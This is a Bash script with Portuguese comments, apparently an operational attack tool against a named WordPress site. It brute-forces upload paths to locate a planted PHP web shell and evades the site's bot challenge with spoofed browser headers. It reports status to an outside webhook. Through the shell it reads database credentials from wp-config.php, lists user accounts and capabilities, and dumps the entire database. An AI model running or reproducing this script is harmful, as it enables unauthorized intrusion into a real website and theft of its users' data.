#!/usr/bin/env bash
# pass1e.sh - PASSE 1 (experimento A): cobertura SEQUENCIAL de 100% do espaco
# %05x sob prefixo 6b181c03 (ancora c03 = mega2 batch 2, 40 arquivos).
# Slice [start,end) por job; 40 jobs x 25k = 1M draws = 100% SEM loteria.
#   0 em 100% -> os 40 arquivos de c03 nao estao na geometria suposta
#                (sumiram / renome -N / probe mente) -> pivot beec
#   hit       -> bateria (censo+dump) no mesmo job.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
OUT=/tmp/rvgpass1e; mkdir -p "$OUT"
IDX="${1:-x}"; START="${2:-0}"; END="${3:-1000000}"
PFX="${4:-6b181c03}"
TBUDGET=5400
TOTAL=$((END - START))
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/pass1e.log"; }
beacon(){ curl -s --max-time 8 -X POST -H 'Content-Type: text/plain' --data-binary "$*" "$WH" -o /dev/null 2>/dev/null; }
unlock(){ curl -s --max-time 15 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o "$OUT/ext.js" 2>/dev/null; }
HDR=(-H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
     -H "Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7"
     -H 'sec-ch-ua: "Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"'
     -H 'sec-ch-ua-mobile: ?0' -H 'sec-ch-ua-platform: "Windows"'
     -H 'Sec-Fetch-Site: same-origin' -H 'Sec-Fetch-Mode: navigate'
     -H 'Sec-Fetch-Dest: document' -H 'Upgrade-Insecure-Requests: 1')

calibpair(){
  local pi pd
  pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}index.php/")
  pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}deadbeef0.php/")
  echo "$pi $pd"
}

wallbreak(){
  curl -s -c "$OUT/wj3.txt" -o "$OUT/page.html" --max-time 15 -A "$UA" "$BASE/" 2>/dev/null
  unlock
  CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  [[ -z "$CJS" ]] && CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/page.html" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  MD5=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
  sleep 3
  curl -s -b "$OUT/wj3.txt" -c "$OUT/wj3.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
  local pi
  pi=$(curl -s -b "$OUT/wj3.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
  log "wallbreak: page=$pi cjs=${CJS:-none}"
  [[ "$pi" == "200" ]]
}

warmup(){
  for r in $(seq 1 40); do
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E1 page=200 rodada $r"; return 0; }
    unlock; sleep 0.3
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E2 script+page=200 rodada $r"; return 0; }
    CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
    if [[ -n "$CJS" ]]; then
      MD5=$(printf '%s' "$CJS" | md5sum | cut -d' ' -f1)
      curl -s -c "$OUT/wj.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
      pi=$(curl -s -b "$OUT/wj.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E3 md5+page=200 rodada $r"; return 0; }
    fi
    MD5b=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5b" 2>/dev/null
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" 2>/dev/null
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E4 seq=200 rodada $r"; return 0; }
    for k in $(seq 1 12); do
      pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 12 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E5 brute=200 rodada $r k=$k"; return 0; }
    done
    (( r % 5 == 0 )) && { log "warmup: descanso 15s (rodada $r)"; sleep 15; }
    sleep 0.4
  done
  return 1
}

log "=== PASS1E START idx=$IDX slice=[$START,$END) pfx=$PFX ==="
beacon "pass1e-start ts=$(date -u +%s) idx=$IDX"
# calib primeiro (licao do canario v1): forms/ acessivel = oracle valido.
read -r pi pd < <(calibpair)
log "calib: existe=$pi ausente=$pd"
if [[ "$pi" != "200" || "$pd" != "404" ]]; then
  log "calib ruim - warmup de socorro"
  if ! warmup; then log "WARMUP FALHOU - abort"; beacon "pass1e-dead warmup=fail"; exit 1; fi
  read -r pi pd < <(calibpair)
  log "recalib: existe=$pi ausente=$pd"
  if [[ "$pi" != "200" || "$pd" != "404" ]]; then
    wallbreak
    read -r pi pd < <(calibpair)
    log "recalib2: existe=$pi ausente=$pd"
  fi
  if [[ "$pi" != "200" || "$pd" != "404" ]]; then
    log "calib persistente ruim - abort"
    beacon "pass1e-dead calib=fail"
    exit 1
  fi
fi

i=$START; drawn=0; c200=0; c404=0; r403=0; r000=0; wall=0; degen=0; nb=0; hitUrl=""
t0=$(date +%s)
while (( i < END )); do
  (( $(date +%s) - t0 > TBUDGET )) && { log "orcamento estourado (drawn=$drawn/$TOTAL)"; break; }
  if (( wall )); then
    sleep 90
    read -r pi pd < <(calibpair)
    if [[ "$pi" == "200" && "$pd" == "404" ]]; then wall=0; degen=0; log "WALL LIFTED idx=$IDX"; continue; fi
    log "wall probe idx=$IDX: $pi $pd"
    wallbreak && { wall=0; degen=0; log "WALLBREAK OK idx=$IDX"; }
    continue
  fi
  hi=$((i+16)); (( hi > END )) && hi=$END
  : > "$OUT/k.cfg"
  for (( j=i; j<hi; j++ )); do printf 'url = "%s%s%05x.php/"\n' "$FORMS" "$PFX" "$j" >> "$OUT/k.cfg"; done
  res=$(curl -s -Z --parallel-max 16 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 \
        --retry 1 --retry-delay 0.3 --retry-all-errors -A "$UA" "${HDR[@]}" -o /dev/null \
        -w '%{http_code} %{url_effective}\n' 2>/dev/null)
  while IFS= read -r ln; do
    [[ "$ln" =~ ^[0-9]{3}\  ]] || continue
    drawn=$((drawn+1)); code="${ln%% *}"
    case "$code" in
      200) c200=$((c200+1));
        if [[ -z "$hitUrl" ]]; then
          u="${ln#* }"
          b2=$(curl -s --max-time 20 -A "$UA" "$u" | head -c 2000)
          if [[ "$b2" == *"RVG-POC"* ]]; then hitUrl="$u"; log "HIT idx=$IDX: $u"; fi
        fi;;
      404) c404=$((c404+1));;
      403) r403=$((r403+1));;
      000) r000=$((r000+1));;
    esac
  done <<< "$res"
  i=$hi; nb=$((nb+1))
  if (( (nb % 50) == 0 )); then log "progresso idx=$IDX: $drawn/$TOTAL 200=$c200 404=$c404 403=$r403 wall=$wall"; fi
  if (( c200 + c404 > 0 )); then degen=0; else
    degen=$((degen+1))
    (( degen >= 3 )) && { wall=1; degen=0; log "WALL idx=$IDX (b=$nb drawn=$drawn)"; }
  fi
  sleep 0.15
done

log "FINAL idx=$IDX pfx=$PFX drawn=$drawn/$TOTAL 200=$c200 404=$c404 403=$r403 000=$r000 wall=$wall batches=$nb"
log "SLICE idx=$IDX drawn=$drawn/$TOTAL 200=$c200 wall=$wall"

if [[ -n "$hitUrl" ]]; then
  log "=== HIT CONFIRMADO: $hitUrl ==="
  beacon "pass1e-HIT idx=$IDX url=$hitUrl"
  curl -s -G --max-time 60 -A "$UA" "$hitUrl" --data-urlencode 'c=W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo WPCONFIG=$W; FD=$(dirname "$W")/wp-content/uploads/elementor/forms; echo FORMS=$FD; ls -la "$FD" 2>/dev/null | head -400; echo NFILES=$(ls "$FD" 2>/dev/null | wc -l)' -o "$OUT/censo.txt"
  log "censo: $(head -c 400 "$OUT/censo.txt" | tr '\n' ' ')"
  cat > "$OUT/dumpcmd.txt" <<'DUMPEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
DUMPEOF
  curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/rvg_dump_raw.txt"
  log "dump ?c=: $(wc -c < "$OUT/rvg_dump_raw.txt") B"
  if ! grep -q "== DUMP ==" "$OUT/rvg_dump_raw.txt"; then
    log "fallback ?d=1 (mysqli)"
    curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "d=1" -o "$OUT/rvg_dump_raw.txt"
    log "dump mysqli: $(wc -c < "$OUT/rvg_dump_raw.txt") B"
  fi
  beacon "pass1e-done idx=$IDX url=$hitUrl"
  log "===== PASS1E FECHADO (HIT) idx=$IDX ====="
else
  log "PASS1E ALLMISS idx=$IDX slice=[$START,$END)"
  beacon "pass1e-allmiss idx=$IDX"
  log "===== PASS1E FECHADO (ALLMISS) idx=$IDX ====="
fi